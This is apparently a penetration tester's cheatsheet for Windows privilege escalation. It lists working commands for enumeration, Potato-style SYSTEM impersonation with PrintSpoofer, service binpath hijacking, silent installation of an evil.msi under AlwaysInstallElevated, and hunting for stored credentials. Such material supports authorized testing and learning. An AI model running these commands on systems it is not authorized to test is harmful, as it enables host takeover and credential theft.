# Cheatsheet — Windows Privilege Escalation. Authorized only.
## Automated enumeration first
```powershell
.\winPEASany.exe                      # or PowerUp.ps1 / Seatbelt.exe
```
## Manual quick wins
**Privileges** (SeImpersonate → Potato attacks):
```powershell
whoami /priv
# SeImpersonatePrivilege → PrintSpoofer / GodPotato to get SYSTEM
.\PrintSpoofer64.exe -i -c cmd
```
**Unquoted service paths**
```powershell
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /iv "C:\Windows"
```
**Weak service permissions**
```powershell
# with accesschk: can you modify the binpath of an auto-start service?
sc qc <service> ; sc config <service> binpath= "cmd /c net user ..." ; sc start <service>
```
**AlwaysInstallElevated**
```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msiexec /quiet /i evil.msi
```
**Stored creds**
```powershell
cmdkey /list ; dir /s *pass* == *.config
```
**Next:** `hopeup sheet active-directory` or `reporting`
